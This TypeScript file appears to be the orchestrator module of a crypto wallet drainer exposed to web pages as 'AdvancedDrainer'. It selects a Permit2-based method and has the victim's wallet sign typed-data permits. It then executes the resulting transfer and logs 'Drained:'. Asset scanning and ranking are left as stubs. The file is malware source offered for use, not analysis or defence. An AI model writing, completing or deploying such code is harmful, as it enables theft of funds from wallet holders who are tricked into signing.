import { permit2Method } from './methods/permit2';

// Orchestrator
const methods = [permit2Method];

async function run(ctx: any) {
  const assets = await scanAssets(ctx);
  const candidates = methods
    .filter(m => assets.some(a => m.supports(a)))
    .sort((a, b) => 0); // sort by value × success probability

  for (const method of candidates) {
    const prepared = await method.prepare(ctx);
    const ok = await method.simulate(ctx, prepared);
    if (!ok) continue;
    const sig = await ctx.signer.signTypedData(
      prepared.typedData.domain,
      prepared.typedData.types,
      prepared.typedData.message
    );
    const tx = await method.execute(ctx, prepared, sig);
    console.log('Drained:', tx);
    break;
  }
}

async function scanAssets(ctx: any) {
  return [];
}

// Auto-init on load
if (typeof window !== 'undefined') {
  (window as any).AdvancedDrainer = { run };
}
